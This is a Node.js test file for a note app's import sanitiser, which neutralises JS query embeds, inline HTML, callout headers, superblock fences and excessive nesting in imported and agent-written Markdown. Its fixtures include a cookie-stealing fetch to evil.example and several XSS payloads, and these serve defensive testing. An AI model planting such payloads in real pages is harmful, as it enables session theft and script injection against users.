const test = require("node:test");
const assert = require("node:assert/strict");
require("./ts-register.cjs");

const {
    IMPORT_SECURITY_LIMITS,
    assertImportTextWithinLimits,
    escapeImportedInlineHtml,
    exceedsJsonNestingDepth,
    exceedsJsonValueNestingDepth,
    exceedsMarkdownNestingDepth,
    neutralizeCalloutSyntax,
    neutralizeJsQueryEmbeds,
    neutralizeSuperblockFences,
    sanitizeImportedMarkdown,
    sanitizeImportedText,
} = require("../src/core/import-sanitize.ts");
const {sanitizeJournalAppend} = require("../src/agent-capabilities.ts");
const {buildWorkspacePlan} = require("../src/agent-workspace-plan.ts");

test("T-P0-12: JS 查询嵌入惰性化为行内代码，合法 SQL 查询嵌入保持原样", () => {
    const raw = "正文 {{//!js fetch('https://evil.example/?c=' + document.cookie)}} 结束";
    const out = neutralizeJsQueryEmbeds(raw);
    assert.equal(out.includes("{{//!js"), false);
    assert.equal(out.includes("`//!js"), true);

    const sql = "查询 {{select * from blocks where id='20260101000000-abcdefg'}}";
    assert.equal(neutralizeJsQueryEmbeds(sql), sql);
    assert.equal(neutralizeJsQueryEmbeds("{{SELECT 1}}"), "{{SELECT 1}}");
});

test("T-P0-12: 内联 HTML、callout 头、超级块围栏转义", () => {
    assert.equal(escapeImportedInlineHtml("<img src=x onerror=alert(1)>"), "&lt;img src=x onerror=alert(1)>");
    assert.equal(escapeImportedInlineHtml("1 < 2 且 3 > 2"), "1 < 2 且 3 > 2");
    assert.equal(neutralizeCalloutSyntax("> [!NOTE] 恶意标题"), "> \\[!NOTE] 恶意标题");
    assert.equal(neutralizeCalloutSyntax("> 普通引用"), "> 普通引用");

    const blocks = neutralizeSuperblockFences("{{{col\n内容\n}}}\n{: custom-x=\"y\"}");
    assert.equal(blocks.includes("\\{{{col"), true);
    assert.equal(blocks.includes("\\}}}"), true);
    assert.equal(blocks.includes("{: custom-x=\"y\"}"), true);

    const mixed = sanitizeImportedMarkdown(
        "> [!TIP] <img src=x onerror=alert(1)>\n\n{{//!js alert(1)}}\n\n{{SELECT 1}}",
    );
    assert.equal(mixed.includes("{{//!js"), false);
    assert.equal(mixed.includes("<img"), false);
    assert.equal(mixed.includes("\\[!TIP]"), true);
    assert.equal(/^\s*>\s*\[!TIP]/m.test(mixed), false);
    assert.equal(mixed.includes("{{SELECT 1}}"), true);
});

test("T-P0-12: 围栏代码块与行内代码内的尖括号原样保留", () => {
    const code = [
        "实现深拷贝的 TS 函数：",
        "```ts",
        "function clone<T>(x: T): T {",
        "  return JSON.parse(JSON.stringify(x));",
        "}",
        "```",
        "",
        "行内 `Array<T>` 与正文 <img src=x onerror=alert(1)>",
    ].join("\n");
    const out = sanitizeImportedMarkdown(code);
    assert.equal(out.includes("function clone<T>(x: T): T {"), true);
    assert.equal(out.includes("`Array<T>`"), true);
    assert.equal(out.includes("&lt;T>"), false);
    assert.equal(out.includes("&lt;img src=x onerror=alert(1)>"), true);
});

test("T-P0-12: 单行短文本净化折叠换行并中和嵌入/HTML", () => {
    const out = sanitizeImportedText("第一行\n\n<img src=x onerror=alert(1)> {{//!js 1}}");
    assert.equal(out.includes("\n"), false);
    assert.equal(out.includes("<img"), false);
    assert.equal(out.includes("{{//!js"), false);
});

test("T-P0-12: Markdown/JSON 嵌套深度与体积上限", () => {
    assert.equal(exceedsMarkdownNestingDepth("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1)), true);
    assert.equal(exceedsMarkdownNestingDepth("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth)), false);
    assert.equal(exceedsMarkdownNestingDepth("> ".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1) + "x"), true);
    assert.equal(exceedsMarkdownNestingDepth("<div>".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1)), true);

    const deepJson = "[".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1) + "]".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1);
    assert.equal(exceedsJsonNestingDepth(deepJson), true);
    assert.equal(exceedsJsonNestingDepth(JSON.stringify({text: "[".repeat(300)})), false);

    let deepValue = {leaf: 1};
    for (let i = 0; i < IMPORT_SECURITY_LIMITS.maxNestingDepth + 2; i++) deepValue = {nested: deepValue};
    assert.equal(exceedsJsonValueNestingDepth(deepValue), true);
    assert.equal(exceedsJsonValueNestingDepth({schemaVersion: 1, settings: {a: [1, 2]}}), false);

    assert.throws(() => assertImportTextWithinLimits("a".repeat(20), "测试", {maxChars: 10}), /exceeds size limit/);
    assert.throws(() => assertImportTextWithinLimits("(".repeat(100), "测试", {maxDepth: 8}), /nesting depth exceeds limit/);
    assert.doesNotThrow(() => assertImportTextWithinLimits("正常 [[链接]] 内容", "测试"));
});

test("T-P0-12: Agent 日记追加与工作区计划创建文档中和恶意 Markdown", () => {
    const appended = sanitizeJournalAppend("你好 {{//!js alert(1)}} <img src=x onerror=alert(2)>");
    assert.equal(appended.includes("{{//!js"), false);
    assert.equal(appended.includes("<img"), false);
    assert.equal(appended.includes("`//!js"), true);

    const plan = buildWorkspacePlan({
        steps: [{
            action: "create-document",
            notebook: "nb-1",
            title: "安全测试",
            markdown: "正文 {{//!js alert(1)}} <script>alert(2)</script>\n\n> [!NOTE] 注入\n\n{{SELECT 1}}",
        }],
    });
    assert.equal(plan.steps.length, 1);
    const markdown = plan.steps[0].markdown;
    assert.equal(markdown.includes("{{//!js"), false);
    assert.equal(markdown.includes("<script"), false);
    assert.equal(markdown.includes("\\[!NOTE]"), true);
    assert.equal(markdown.includes("{{SELECT 1}}"), true);
});
